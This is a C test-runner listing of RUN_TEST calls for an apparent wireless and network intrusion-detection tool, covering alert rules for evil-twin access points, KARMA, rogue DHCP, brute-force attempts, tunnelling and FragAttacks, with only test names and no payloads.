    RUN_TEST(test_wpa_downgrade_clean_wpa3_is_quiet);
    RUN_TEST(test_peap_nocert_fires);
    RUN_TEST(test_peap_nocert_wording_softer_without_hello_miss);
    RUN_TEST(test_peap_nocert_quiet_when_clean);
    RUN_TEST(test_peap_nocert_my_bssid_is_crit);
    RUN_TEST(test_peap_nocert_rostered_client_is_crit);
#ifdef WITH_SQLITE
    RUN_TEST(test_eap_cert_cn_mismatch_fires_uncorroborated);
    RUN_TEST(test_eap_cert_cn_mismatch_confidence_95_with_evil_twin);
    RUN_TEST(test_eap_cert_cn_mismatch_confidence_95_with_karma_ap);
    RUN_TEST(test_eap_cert_cn_mismatch_quiet_when_cn_matches);
    RUN_TEST(test_eap_cert_cn_mismatch_quiet_without_baseline);
    RUN_TEST(test_eap_cert_cn_mismatch_quiet_without_beacon);
    RUN_TEST(test_eap_cert_cn_mismatch_quiet_without_db);
    RUN_TEST(test_eap_cert_self_signed_fires_warn_uncorroborated);
    RUN_TEST(test_eap_cert_self_signed_crit_with_evil_twin);
    RUN_TEST(test_eap_cert_self_signed_crit_with_karma_ap);
    RUN_TEST(test_eap_cert_self_signed_quiet_when_not_self_signed);
    RUN_TEST(test_eap_cert_self_signed_quiet_without_baseline);
    RUN_TEST(test_eap_cert_self_signed_quiet_without_beacon);
    RUN_TEST(test_eap_cert_self_signed_quiet_without_db);
    RUN_TEST(test_eap_cert_default_fires_on_subject_cn_match);
    RUN_TEST(test_eap_cert_default_fires_on_issuer_cn_match);
    RUN_TEST(test_eap_cert_default_quiet_when_neither_matches);
    RUN_TEST(test_eap_cert_default_fires_regardless_of_unrelated_baseline);
    RUN_TEST(test_eap_outer_identity_leak_fires_must_be_anonymous);
    RUN_TEST(test_eap_outer_identity_leak_quiet_when_anonymous);
    RUN_TEST(test_eap_outer_identity_leak_realm_only_accepts_bare_realm);
    RUN_TEST(test_eap_outer_identity_leak_realm_only_fires_on_full_identity);
    RUN_TEST(test_eap_outer_identity_leak_free_never_fires);
    RUN_TEST(test_eap_outer_identity_leak_quiet_without_baseline);
    RUN_TEST(test_eap_outer_identity_leak_quiet_without_beacon);
#endif
    RUN_TEST(test_eap_cert_cn_mismatch_empty_state_is_quiet);
    RUN_TEST(test_eap_cert_self_signed_empty_state_is_quiet);
    RUN_TEST(test_eap_cert_default_empty_state_is_quiet);
    RUN_TEST(test_eap_outer_identity_leak_empty_state_is_quiet);
    RUN_TEST(test_csa_legit_single_target_quiet);
    RUN_TEST(test_csa_forged_transmitter_is_crit);
    RUN_TEST(test_csa_beacon_address_mismatch_is_not_a_forgery);
    RUN_TEST(test_csa_storm_fires);
    RUN_TEST(test_csa_repeat_of_one_target_is_not_a_storm);
    RUN_TEST(test_csa_target_hosting_a_twin_is_crit);
    RUN_TEST(test_csa_one_alert_per_bssid_not_per_event);
    RUN_TEST(test_rrm_asking_about_its_own_ssid_is_quiet);
    RUN_TEST(test_rrm_fishing_for_a_foreign_ssid_fires);
    RUN_TEST(test_rrm_unheard_asker_does_not_fire);
    RUN_TEST(test_rrm_multi_vap_ssid_history_exonerates);
    RUN_TEST(test_rrm_outsider_surveying_my_ssid_is_crit);
    RUN_TEST(test_rrm_my_own_ap_surveying_my_ssid_is_not_an_outsider);
    RUN_TEST(test_karma_pmkid_harvest_noted);
    RUN_TEST(test_karma_pmkid_from_another_bssid_not_credited);
    RUN_TEST(test_karma_names_no_tool_while_the_table_is_empty);
    RUN_TEST(test_nxdomain_burst_fires_at_threshold);
    RUN_TEST(test_nxdomain_below_threshold_no_fire);
    RUN_TEST(test_nxdomain_outside_window_no_fire);
    RUN_TEST(test_threat_domain_fires_on_ioc);
    RUN_TEST(test_threat_domain_clean_no_fire);
    RUN_TEST(test_threat_ip_fires);
    RUN_TEST(test_arp_spoof_no_alert_on_first_obs);
    RUN_TEST(test_arp_spoof_fires_on_mac_change);
    RUN_TEST(test_arp_spoof_silent_on_same_mac);
    RUN_TEST(test_arp_spoof_skips_multicast_mac);
    RUN_TEST(test_arp_spoof_skips_all_zero_mac);
    RUN_TEST(test_arp_spoof_detail_contains_both_macs);
    RUN_TEST(test_arp_spoof_history_full_evicts_oldest_and_tallies);
    RUN_TEST(test_rogue_dhcp_single_server_no_fire);
    RUN_TEST(test_rogue_dhcp_two_servers_fires);
    RUN_TEST(test_rogue_dhcp_client_requests_dont_count);
    RUN_TEST(test_rogue_dhcp_detail_lists_servers_sorted);
    RUN_TEST(test_rogue_dhcp_match_port_is_server_port);
    RUN_TEST(test_dhcp_opt121_default_route_fires);
    RUN_TEST(test_dhcp_opt121_public_host_32_fires);
    RUN_TEST(test_dhcp_opt121_private_to_own_gateway_no_fire);
    RUN_TEST(test_dhcp_opt121_private_to_other_gateway_fires);
    RUN_TEST(test_dhcp_opt121_no_routes_no_fire);
    RUN_TEST(test_dhcp_opt121_same_shape_one_incident);
    RUN_TEST(test_dhcp_opt121_match_ip_and_port);
    RUN_TEST(test_nr_poison_at_threshold_fires);
    RUN_TEST(test_nr_poison_below_threshold_no_fire);
    RUN_TEST(test_nr_poison_names_outside_window_do_not_count);
    RUN_TEST(test_nr_poison_two_responders_two_incidents);
    RUN_TEST(test_nr_poison_match_ip_and_detail);
    RUN_TEST(test_nr_poison_respects_tune_n);
    RUN_TEST(test_nr_poison_respects_tune_n_raised);
    RUN_TEST(test_nr_poison_mdns_only_below_mdns_threshold_no_fire);
    RUN_TEST(test_nr_poison_mdns_only_at_mdns_threshold_fires);
    RUN_TEST(test_nr_poison_llmnr_only_still_fires_at_default_n);
    RUN_TEST(test_nr_poison_mdns_answers_do_not_help_reach_the_low_bar);
    RUN_TEST(test_nr_poison_detail_shows_the_non_mdns_breakdown);
    RUN_TEST(test_nr_poison_respects_tune_n_mdns_lowered);
    RUN_TEST(test_nr_poison_respects_tune_n_mdns_raised);
    RUN_TEST(test_rogue_ra_single_router_no_fire);
    RUN_TEST(test_rogue_ra_two_routers_fires);
    RUN_TEST(test_rogue_ra_zero_lifetime_dont_count);
    RUN_TEST(test_rogue_ra_detail_lists_routers_sorted);
    RUN_TEST(test_rogue_ra_dedup_same_router);
    RUN_TEST(test_smb1_use_fires_on_smb1_session);
    RUN_TEST(test_smb1_use_no_fire_on_smb2);
    RUN_TEST(test_smb1_use_separate_alert_per_session);
    RUN_TEST(test_kerb_preauth_burst_fires_at_threshold);
    RUN_TEST(test_kerb_preauth_burst_below_threshold_no_fire);
    RUN_TEST(test_kerb_preauth_burst_per_source);
    RUN_TEST(test_ldap_search_flood_fires_at_threshold);
    RUN_TEST(test_ldap_search_flood_below_threshold_no_fire);
    RUN_TEST(test_ldap_search_flood_per_source);
    RUN_TEST(test_bgp_notification_burst_fires_at_threshold);
    RUN_TEST(test_bgp_notification_burst_below_threshold_no_fire);
    RUN_TEST(test_bgp_notification_burst_per_peer_pair);
    RUN_TEST(test_ssh_brute_force_idle_flow_stops);
    RUN_TEST(test_ssh_brute_force_fires_at_threshold);
    RUN_TEST(test_ssh_brute_force_below_threshold_no_fire);
    RUN_TEST(test_ssh_brute_force_per_pair);
    RUN_TEST(test_rdp_brute_force_idle_flow_stops);
    RUN_TEST(test_rdp_brute_force_fires_at_threshold);
    RUN_TEST(test_rdp_brute_force_below_threshold_no_fire);
    RUN_TEST(test_rdp_brute_force_per_pair);
    RUN_TEST(test_rdp_brute_force_no_cookie);
    RUN_TEST(test_snmp_community_brute_idle_flow_stops);
    RUN_TEST(test_snmp_community_brute_fires_at_threshold);
    RUN_TEST(test_snmp_community_brute_below_threshold_no_fire);
    RUN_TEST(test_snmp_community_brute_per_pair);
    RUN_TEST(test_mqtt_brute_idle_connects_stop);
    RUN_TEST(test_mqtt_brute_idle_fails_stop);
    RUN_TEST(test_mqtt_brute_fires_at_connect_threshold);
    RUN_TEST(test_mqtt_brute_fires_at_fail_threshold);
    RUN_TEST(test_mqtt_brute_below_both_thresholds_no_fire);
    RUN_TEST(test_mqtt_brute_per_pair);
    RUN_TEST(test_rogue_dhcp_dedup_same_server);
    RUN_TEST(test_evil_twin_open_plus_wpa2_fires);
    RUN_TEST(test_evil_twin_two_wpa2_no_fire);
    RUN_TEST(test_evil_twin_two_open_no_fire);
    RUN_TEST(test_evil_twin_different_ssids_no_fire);
    RUN_TEST(test_evil_twin_detail_contains_bssids_and_ssid);
    RUN_TEST(test_evil_twin_same_cipher_diff_oui_fires_warn);
    RUN_TEST(test_evil_twin_same_cipher_same_oui_no_fire);
    RUN_TEST(test_evil_twin_mutual_neighbors_demote_not_erase);
    RUN_TEST(test_evil_twin_one_way_neighbor_does_not_erase);
    RUN_TEST(test_evil_twin_spoofed_neighbor_cannot_demote_hard_signal);
    RUN_TEST(test_evil_twin_unrelated_neighbors_still_fires);
    RUN_TEST(test_evil_twin_no_neighbor_reports_still_fires);
    RUN_TEST(test_evil_twin_neighbors_do_not_excuse_open_clone);
    RUN_TEST(test_infrastructure_peers_predicate);
    RUN_TEST(test_inventory_same_oui_clone_fires);
    RUN_TEST(test_inventory_mismatch_survives_spoofed_neighbour);
    RUN_TEST(test_inventory_approved_mixed_vendor_is_silent);
    RUN_TEST(test_inventory_silence_about_an_ssid_is_not_approval);
    RUN_TEST(test_no_inventory_keeps_slice1_behaviour);
    RUN_TEST(test_inventory_hash_stamped_on_consulting_alerts);
    RUN_TEST(test_site_lands_in_the_pair_key);
    RUN_TEST(test_inventory_approved_weak_pair_demotes_not_silences);
    RUN_TEST(test_my_bssid_flag_unions_into_the_anchor);

    TEST_SUITE("evil twin: impersonator / neighbour / wired (#89 slice 3)");
    RUN_TEST(test_twin_alert_carries_class_and_unknown_wired);
    RUN_TEST(test_twin_alert_without_inventory_is_unchanged);
    RUN_TEST(test_twin_alert_outside_estate_is_neighbor_not_silenced);
    RUN_TEST(test_weak_strong_approved_pair_is_declared_class);
    RUN_TEST(test_weak_strong_without_inventory_class_stays_unknown);
    RUN_TEST(test_twin_alert_correlator_supplies_wired_state);
    RUN_TEST(test_non_pair_rules_carry_no_pair_axes);

    TEST_SUITE("evil twin: trust anchors removed (#89)");
    RUN_TEST(test_evil_twin_same_oui_clone_with_ie_mismatch_fires);
    RUN_TEST(test_evil_twin_same_oui_attacker_tool_fires_crit);
    RUN_TEST(test_evil_twin_confidence_is_independent_of_severity);
    RUN_TEST(test_evil_twin_reports_suspected_with_clamped_confidence);
    RUN_TEST(test_evil_twin_confidence_floors_not_zeroes);
    RUN_TEST(test_evil_twin_open_impersonation_high_confidence);
    RUN_TEST(test_alert_pair_key_is_order_independent);
    RUN_TEST(test_alert_pair_key_separates_rule_site_and_profile);
    RUN_TEST(test_evil_twin_two_same_security_pairs_one_ssid_both_survive);
    RUN_TEST(test_evil_twin_two_weak_clones_one_ssid_both_survive);
    RUN_TEST(test_evil_twin_rule_emits_canonical_pair_key);
    RUN_TEST(test_twin_evidence_score_exposes_signals);
    RUN_TEST(test_twin_pair_order_is_deterministic);
    RUN_TEST(test_infrastructure_peers_clamps_neighbor_count);

    TEST_SUITE("alerts: operator-designated networks (#52)");
    RUN_TEST(test_my_net_recon_uncorroborated_is_low_and_unqualified);
    RUN_TEST(test_my_net_recon_sustained_probing_is_corroborated);
    RUN_TEST(test_my_net_recon_multiple_designated_ssids_corroborate);
    RUN_TEST(test_my_net_recon_random_mac_alone_does_not_corroborate);
    RUN_TEST(test_my_net_recon_randomised_probe_with_real_assoc_no_fire);
    RUN_TEST(test_my_net_recon_correlated_assoc_either_slot);
    RUN_TEST(test_my_net_recon_correlated_foreign_assoc_still_fires);
    RUN_TEST(test_my_net_recon_rostered_device_no_fire);
    RUN_TEST(test_my_net_recon_associated_client_no_fire);
    RUN_TEST(test_my_net_recon_assoc_by_designated_bssid_no_fire);
    RUN_TEST(test_my_net_recon_unrelated_assoc_still_fires);
    RUN_TEST(test_my_net_recon_other_ssid_no_fire);
    RUN_TEST(test_my_net_recon_no_designation_no_fire);
    RUN_TEST(test_my_net_recon_matches_any_pnl_slot);
    RUN_TEST(test_my_net_recon_clamps_ssid_count);
    RUN_TEST(test_my_net_recon_self_iface_mac_no_fire);
    RUN_TEST(test_my_net_recon_self_monitor_radio_no_fire);
    RUN_TEST(test_my_net_recon_stranger_still_fires_beside_self);
    RUN_TEST(test_my_net_recon_self_randomised_sibling_still_exonerated);
#ifdef WITH_SQLITE
    RUN_TEST(test_my_net_recon_db_assoc_within_window_no_fire);
    RUN_TEST(test_my_net_recon_db_assoc_older_than_window_fires);
#endif
    RUN_TEST(test_my_net_recon_without_a_database_still_fires);
    RUN_TEST(test_deauth_flood_on_my_bssid_escalates_crit);
    RUN_TEST(test_deauth_flood_elsewhere_stays_warn);
    RUN_TEST(test_deauth_flood_no_designation_stays_warn);

    TEST_SUITE("alerts: recurring transit (#54)");
    RUN_TEST(test_recurring_transit_fires_at_threshold);
    RUN_TEST(test_recurring_transit_self_device_demoted_and_tagged);
    RUN_TEST(test_recurring_transit_rostered_device_demoted_and_tagged);
    RUN_TEST(test_recurring_transit_unrostered_device_stays_warn);
    RUN_TEST(test_recurring_transit_both_rosters_is_self);
    RUN_TEST(test_recurring_transit_tag_does_not_split_the_incident);
    RUN_TEST(test_two_passes_do_not_fire);
    RUN_TEST(test_stale_passes_do_not_fire);
    RUN_TEST(test_no_transits_no_fire);

    TEST_SUITE("alerts: Block-Ack paralysis / Bl0ck (#70)");
    RUN_TEST(test_blockack_attack_fires_warn_without_ownership);
    RUN_TEST(test_blockack_attack_self_device_demoted_and_tagged);
    RUN_TEST(test_blockack_attack_rostered_device_is_not_self);

    TEST_SUITE("alerts: unknown device on my network (#55)");
    RUN_TEST(test_unknown_device_on_my_network_fires);
    RUN_TEST(test_rostered_device_does_not_fire);
    RUN_TEST(test_unknown_device_on_foreign_network_no_fire);
    RUN_TEST(test_unknown_device_matches_by_designated_bssid);
    RUN_TEST(test_roster_without_designation_is_inert);
    RUN_TEST(test_designation_without_roster_is_inert);
    RUN_TEST(test_unknown_device_self_iface_no_fire);
    RUN_TEST(test_unconfigured_is_inert);
    RUN_TEST(test_unknown_device_notes_randomised_mac);

    TEST_SUITE("alerts: channel RF degradation (B3)");
    RUN_TEST(test_rf_degraded_fires_at_threshold);
    RUN_TEST(test_rf_degraded_below_threshold_no_fire);
    RUN_TEST(test_rf_degraded_unknown_ratio_no_fire);
    RUN_TEST(test_rf_degraded_is_per_channel);
    RUN_TEST(test_rf_degraded_no_channels_no_fire);
    RUN_TEST(test_evil_twin_diff_cipher_same_ssid_no_fire);
    RUN_TEST(test_evil_twin_same_open_diff_oui_no_fire);
    RUN_TEST(test_evil_twin_open_plus_wpa2_diff_oui_still_crit);
    RUN_TEST(test_evil_twin_same_cipher_diff_oui_pair_dedups);
    RUN_TEST(test_evil_twin_vendor_hash_mismatch_escalates_crit);
    RUN_TEST(test_evil_twin_vendor_hash_match_stays_warn);
    RUN_TEST(test_evil_twin_vendor_hash_zero_no_escalate);
    RUN_TEST(test_evil_twin_hak5_oui_escalates_crit);
    RUN_TEST(test_evil_twin_espressif_oui_escalates_crit);
    RUN_TEST(test_evil_twin_diff_oui_no_signals_stays_warn);
    RUN_TEST(test_evil_twin_proximity_fires_at_threshold);
    RUN_TEST(test_evil_twin_proximity_below_threshold_no_fire);
    RUN_TEST(test_evil_twin_proximity_large_swing_fires);
    RUN_TEST(test_evil_twin_proximity_unseen_min_no_fire);
    RUN_TEST(test_evil_twin_proximity_unseen_max_no_fire);
    RUN_TEST(test_evil_twin_proximity_per_bssid);
    RUN_TEST(test_evil_twin_proximity_lone_bssid_no_fire);
    RUN_TEST(test_evil_twin_proximity_fires_on_a_weak_strong_pair);
    RUN_TEST(test_evil_twin_proximity_sibling_radio_is_no_candidate);
    RUN_TEST(test_evil_twin_proximity_noise_floor_swing_no_fire);
    RUN_TEST(test_evil_twin_proximity_quiet_while_the_sensor_moves);
    RUN_TEST(test_evil_twin_proximity_moving_boundaries);
    RUN_TEST(test_evil_twin_proximity_open_pair_is_no_candidate);
    RUN_TEST(test_evil_twin_proximity_only_the_accused_half);
    RUN_TEST(test_evil_twin_attack_chain_fires_crit);
    RUN_TEST(test_evil_twin_attack_chain_stale_deauth_no_fire);
    RUN_TEST(test_evil_twin_attack_chain_no_twin_no_fire);
    RUN_TEST(test_evil_twin_attack_chain_no_flood_no_fire);
    RUN_TEST(test_evil_twin_attack_chain_reverse_direction);
    RUN_TEST(test_evil_twin_taint_clear_drops_entries);
    RUN_TEST(test_taint_ttl_honours_test_clock);
    RUN_TEST(test_evil_twin_taint_concurrent_mark_query);
    RUN_TEST(test_e2e_full_attack_chain);
    RUN_TEST(test_e2e_clean_baseline_no_alerts);
    RUN_TEST(test_karma_three_ssids_fires);
    RUN_TEST(test_karma_pineapple_pairing_is_context_only);
    RUN_TEST(test_karma_corroborated_verdict_is_crit);
    RUN_TEST(test_karma_names_the_tool_from_fingerprint_flags);
    RUN_TEST(test_karma_two_ssids_no_fire);
    RUN_TEST(test_karma_one_ssid_no_fire);
    RUN_TEST(test_karma_pnl_overlap_in_detail);
    RUN_TEST(test_karma_single_pnl_hit_is_uncorroborated);
    RUN_TEST(test_karma_pnl_hits_spread_across_clients_no_escalation);
    RUN_TEST(test_karma_confidence_keys_on_the_corroborated_station);
    RUN_TEST(test_karma_ie_collapse_pays_confidence_not_severity);
    RUN_TEST(test_karma_ie_variety_lowers_confidence);
    RUN_TEST(test_karma_uniform_ies_cost_no_confidence);
    RUN_TEST(test_karma_unknown_fingerprints_state_nothing);
    RUN_TEST(test_karma_detail_names_the_corroborating_station);
    RUN_TEST(test_karma_alert_key_is_the_shared_one);
    RUN_TEST(test_karma_unrelated_deauth_flood_no_chain);
    RUN_TEST(test_karma_deauth_then_lure_shared_victim_in_detail);
    RUN_TEST(test_karma_stale_deauth_no_chain_note);
    RUN_TEST(test_ssid_confusion_wpa3_to_wpa2_fires);
    RUN_TEST(test_ssid_confusion_identical_posture_no_fire);
    RUN_TEST(test_ssid_confusion_mfp_drop_fires);
    RUN_TEST(test_ssid_confusion_enterprise_akm_downgrade_fires);
    RUN_TEST(test_ssid_confusion_enterprise_both_8021x_no_fire);
    RUN_TEST(test_ssid_confusion_different_ssid_no_fire);
    RUN_TEST(test_ssid_confusion_open_weak_side_defers_to_twin);
    RUN_TEST(test_mgmt_fuzz_crit_at_five);
    RUN_TEST(test_mgmt_fuzz_warn_at_three);
    RUN_TEST(test_mgmt_fuzz_clean_no_fire);
    RUN_TEST(test_mgmt_fuzz_below_warn_no_fire);
    RUN_TEST(test_rogue_radius_weak_method_crit);
    RUN_TEST(test_rogue_radius_identity_leak_warn);
    RUN_TEST(test_rogue_radius_clean_no_fire);
    RUN_TEST(test_dns_tunnel_fires_on_long_subdomain_burst);
    RUN_TEST(test_dns_tunnel_normal_traffic_no_fire);
    RUN_TEST(test_dns_tunnel_few_long_no_fire);
    RUN_TEST(test_icmp_tunnel_fires);
    RUN_TEST(test_icmp_tunnel_small_pings_no_fire);
    RUN_TEST(test_icmp_tunnel_single_large_ping_no_fire);
    RUN_TEST(test_icmp_tunnel_spread_across_pairs_no_fire);
    RUN_TEST(test_icmp_tunnel_v6_fires);
    RUN_TEST(test_icmp_tunnel_detail_keeps_full_v6_addrs);
    RUN_TEST(test_probe_flood_fires_on_high_rate);
    RUN_TEST(test_probe_flood_low_total_no_fire);
    RUN_TEST(test_probe_flood_exactly_at_frame_threshold_fires);
    RUN_TEST(test_probe_flood_one_below_frame_threshold_no_fire);
    RUN_TEST(test_probe_flood_detail_contains_mac);
    RUN_TEST(test_probe_flood_short_burst_fires);
    RUN_TEST(test_attack_tool_ua_sqlmap_fires);
    RUN_TEST(test_attack_tool_ua_nmap_case_insensitive);
    RUN_TEST(test_attack_tool_ua_normal_browser_no_fire);
    RUN_TEST(test_attack_path_response_is_not_an_attacker);
    RUN_TEST(test_attack_tool_ua_response_is_not_an_attacker);
    RUN_TEST(test_attack_path_traversal_fires);
    RUN_TEST(test_attack_path_sqli_fires);
    RUN_TEST(test_attack_path_log4shell_fires);
    RUN_TEST(test_attack_path_xss_fires);
    RUN_TEST(test_attack_path_normal_no_fire);
    RUN_TEST(test_attack_path_pair_fires_once_on_client);
    RUN_TEST(test_attack_path_response_only_no_fire);
    RUN_TEST(test_attack_tool_ua_response_no_fire);
    RUN_TEST(test_weak_tls_tls10_fires);
    RUN_TEST(test_weak_tls_sslv3_fires);
    RUN_TEST(test_weak_tls_tls13_no_fire);
    RUN_TEST(test_weak_tls_tls12_no_fire);
    RUN_TEST(test_no_monitor_mode_fires_when_no_monitor_iface);
    RUN_TEST(test_no_monitor_mode_no_fire_when_monitor_present);
    RUN_TEST(test_no_monitor_mode_no_fire_when_no_ifaces_yet);

    TEST_SUITE("MITRE ATT&CK technique tagging");
    RUN_TEST(test_attack_technique_populated_on_fire);
    RUN_TEST(test_attack_technique_shape_valid);
    RUN_TEST(test_attack_technique_posture_alert_is_empty);
    RUN_TEST(test_attack_technique_lookup_covers_all_alert_types);

    TEST_SUITE("alerts dedup");
    RUN_TEST(test_dedup_increments_count);
    RUN_TEST(test_distinct_keys_create_distinct_alerts);

    TEST_SUITE("alerts snapshot");
    RUN_TEST(test_snapshot_newest_first);

    TEST_SUITE("view_alerts");
    RUN_TEST(test_view_draw_empty);
    RUN_TEST(test_view_draw_populated);
    RUN_TEST(test_view_detail_first_seen_is_not_last_seen);
    RUN_TEST(test_view_detail_times_the_incident_not_the_finding);
    RUN_TEST(test_view_key_nav);
    RUN_TEST(test_view_key_clear);

    TEST_SUITE("alerts: FragAttacks (#75)");
    RUN_TEST(test_frag_plaintext_fires);
    RUN_TEST(test_frag_bcast_fires);
    RUN_TEST(test_frag_amsdu_fires);
    RUN_TEST(test_frag_amsdu_eapol_fires);
    RUN_TEST(test_frag_amsdu_eapol_silent_on_ordinary_aggregation);
    RUN_TEST(test_frag_mixkey_fires);
    RUN_TEST(test_frag_mixkey_silent_without_a_rekey);
    RUN_TEST(test_frag_pn_gap_and_eapol_relay_fire);
    RUN_TEST(test_frag_quiet_on_an_open_network);
    RUN_TEST(test_frag_eapol_relay_quiet_on_an_ap_mld);
    RUN_TEST(test_frag_eapol_relay_names_the_sibling_guess);

    TEST_SUITE("alerts: SAE/PSK split (#74)");
    RUN_TEST(test_sae_psk_split_fires);
    RUN_TEST(test_sae_psk_split_same_vendor_is_warn);
    RUN_TEST(test_sae_psk_split_escalates_when_taken);
    RUN_TEST(test_transition_mode_is_not_a_split);
    RUN_TEST(test_sae_psk_split_quiet_cases);
    RUN_TEST(test_sae_psk_split_covers_the_akm_families);
    RUN_TEST(test_sae_psk_split_fires_once_per_ssid);

    TEST_SUITE("alerts: SAE/PSK regression (#74)");
#ifdef WITH_SQLITE
    RUN_TEST(test_sae_psk_regression_fires);
#endif
    RUN_TEST(test_sae_psk_regression_silent_without_a_database);

    TEST_SUITE("alerts: action-frame coverage (#76)");
    RUN_TEST(test_sa_query_flood_alert_fires);
    RUN_TEST(test_mfp_unprotected_alert_fires);
    RUN_TEST(test_action_alerts_quiet_on_an_ordinary_bss);

    TEST_SUITE("alerts: BTM-steered twin marker (#76)");
    RUN_TEST(test_twin_marked_when_btm_steered_at_it);
    RUN_TEST(test_twin_unmarked_without_a_matching_candidate);
    RUN_TEST(test_twin_unmarked_for_non_imminent_steers);
    RUN_TEST(test_twin_steer_window_expires);
    RUN_TEST(test_cleartext_cred_ipv6_distinct_users_not_coalesced);
    RUN_TEST(test_weak_strong_twin_also_names_the_steerer);

    TEST_SUITE("alerts: one device is not a twin pair (#188)");
    RUN_TEST(test_twin_dual_band_radios_of_one_device_are_silent);
    RUN_TEST(test_twin_vendor_ie_hash_is_not_compared_across_bands);
    RUN_TEST(test_twin_locally_administered_bssids_have_no_oui);
    RUN_TEST(test_twin_self_steer_is_not_a_hard_signal);
    RUN_TEST(test_twin_second_transmitter_same_band_is_still_crit);
    RUN_TEST(test_twin_sibling_does_not_excuse_an_inventory_mismatch);
    RUN_TEST(test_twin_sibling_test_boundaries);
    RUN_TEST(test_twin_late_arrival_lifts_a_locally_administered_rogue);
    RUN_TEST(test_twin_late_arrival_does_not_lift_a_same_vendor_mesh);
    RUN_TEST(test_twin_late_arrival_needs_both_on_the_air);
    RUN_TEST(test_twin_late_arrival_is_not_read_off_a_moving_sensor);
    RUN_TEST(test_twin_late_arrival_needs_a_name_new_to_the_session);
    RUN_TEST(test_twin_an_ap_that_returns_is_not_a_late_arrival);
    RUN_TEST(test_twin_detail_fits_with_every_phrase);
    /* #232 — the weak/strong branch's own guards. */
    RUN_TEST(test_twin_weak_single_beacon_band_sibling_is_not_crit);
    RUN_TEST(test_twin_weak_band_sibling_alone_is_not_crit);
    RUN_TEST(test_twin_weak_side_needs_the_beacon_floor);
    RUN_TEST(test_twin_weak_side_malformed_ies_are_not_crit);
    RUN_TEST(test_twin_weak_clone_heard_in_earnest_is_still_crit);
    RUN_TEST(test_twin_open_clone_cannot_buy_a_demotion_with_bad_ies);
    RUN_TEST(test_twin_weak_hard_signal_survives_the_new_guards);
    RUN_TEST(test_twin_chain_does_not_name_a_devices_own_radio);
    RUN_TEST(test_twin_chain_reads_no_oui_from_a_local_address);
    RUN_TEST(test_twin_an_announcement_as_another_radio_is_no_alibi);
    RUN_TEST(test_twin_issue_188_field_pairs_classify);
    RUN_TEST(test_twin_carrier_ssid_is_context);
    RUN_TEST(test_twin_faint_bounds);

    TEST_SUITE("alerts: open device-onboarding SoftAP (#80)");
    RUN_TEST(test_open_setup_ap_fires);
    RUN_TEST(test_open_setup_ap_covers_the_pattern_table);
    RUN_TEST(test_open_setup_ap_quiet_on_public_hotspots);
    RUN_TEST(test_open_setup_ap_quiet_when_encrypted);
    RUN_TEST(test_open_setup_ap_quiet_on_empty_ssid);
    RUN_TEST(test_open_setup_ap_quiet_on_ordinary_open_ssid);
    RUN_TEST(test_open_setup_ap_fires_once_per_bssid);
    RUN_TEST(test_ssid_watch_fires_with_ssid_and_label);
    RUN_TEST(test_ssid_watch_never_carries_the_pattern_text);
    RUN_TEST(test_ssid_watch_quiet_without_a_list_or_a_match);
    RUN_TEST(test_cam_setup_ssid_fires);
    RUN_TEST(test_cam_setup_ssid_covers_the_pattern_table);
    RUN_TEST(test_cam_setup_ssid_fires_when_encrypted);
    RUN_TEST(test_cam_setup_ssid_reports_open_and_unknown_distinctly);
    RUN_TEST(test_cam_setup_ssid_guardrail_precedes_the_table);
    RUN_TEST(test_cam_setup_ssid_quiet_on_empty_and_ordinary_ssid);
    RUN_TEST(test_cam_setup_ssid_fires_once_per_bssid);
    RUN_TEST(test_cam_setup_ssid_does_not_suppress_open_setup_ap);
    RUN_TEST(test_cam_ws_discovery_fires_on_camera);
    RUN_TEST(test_cam_ws_discovery_quiet_on_non_camera);
    RUN_TEST(test_cam_ws_discovery_keys_by_ip_without_uuid);
    RUN_TEST(test_cam_ws_discovery_fires_once_per_device);
    RUN_TEST(test_cam_ws_discovery_two_cameras_two_alerts);

    TEST_SUITE("alerts: surveillance-vendor cloud endpoints (#105)");
    RUN_TEST(test_surv_cloud_sni_fires_on_axon_upload_host);
    RUN_TEST(test_surv_cloud_sni_names_flock_separately);
    RUN_TEST(test_surv_cloud_sni_quiet_on_unrelated_host);
    RUN_TEST(test_surv_cloud_sni_quiet_on_lookalike_host);
    RUN_TEST(test_surv_cloud_sni_quiet_without_sni);
    RUN_TEST(test_surv_cloud_sni_one_alert_per_local_host);
    RUN_TEST(test_surv_cloud_sni_separates_two_local_hosts);
    RUN_TEST(test_surv_cloud_sni_two_vendors_two_alerts);
    RUN_TEST(test_surv_cloud_sni_endpoint_churn_does_not_fill_the_engine);
    RUN_TEST(test_surv_cloud_sni_keys_on_vendor_and_local_host);
    RUN_TEST(test_surv_cloud_sni_names_the_product_family);
    RUN_TEST(test_surv_cloud_sni_ipv6_local_host_is_not_truncated);
    RUN_TEST(test_surv_cloud_sni_has_no_attack_technique);
    RUN_TEST(test_surv_dns_fires_on_verkada_query);
    RUN_TEST(test_surv_dns_quiet_on_response);
    RUN_TEST(test_surv_dns_quiet_on_lookalike_and_unrelated);
    RUN_TEST(test_surv_dns_one_alert_per_local_host);
    RUN_TEST(test_surv_dns_separates_two_local_hosts);
    RUN_TEST(test_surv_dns_separates_two_vendors);
    RUN_TEST(test_surv_dns_qname_churn_does_not_fill_the_engine);
    RUN_TEST(test_surv_dns_and_sni_are_separate_findings);
    RUN_TEST(test_surv_dns_ipv6_local_host_is_not_truncated);
    RUN_TEST(test_surv_dns_longest_qname_survives_in_detail);
    RUN_TEST(test_surv_dns_quiet_on_truncated_qname);
    RUN_TEST(test_surv_dns_wire_name_cut_at_63_does_not_fire);
    RUN_TEST(test_surv_dns_wire_name_of_exactly_63_fires);
    RUN_TEST(test_surv_dns_wire_name_with_nul_octet_does_not_fire);
    RUN_TEST(test_threat_domain_wire_name_cut_at_63_does_not_fire);
    RUN_TEST(test_threat_domain_wire_name_of_exactly_63_fires_crit);
    RUN_TEST(test_threat_domain_wire_name_with_nul_octet_does_not_fire);
    RUN_TEST(test_surv_dns_detail_names_one_stable_qname);
    RUN_TEST(test_surv_cloud_sni_quiet_on_truncated_host);
    RUN_TEST(test_surv_cloud_sni_detail_names_one_stable_host);
    RUN_TEST(test_surv_dns_has_no_attack_technique);

    TEST_SUITE("alerts: WPS PIN brute force (#82 wave 8)");
    RUN_TEST(test_wps_pin_brute_fires_at_threshold);
    RUN_TEST(test_wps_pin_brute_quiet_below_threshold);
    RUN_TEST(test_wps_pin_brute_is_a_rate_not_a_lifetime_count);
    RUN_TEST(test_wps_pin_brute_ignores_nacks_without_m3);
    RUN_TEST(test_wps_pin_brute_sees_through_rotating_macs);
    RUN_TEST(test_wps_pin_brute_one_mac_with_a_uuid_fires_once);
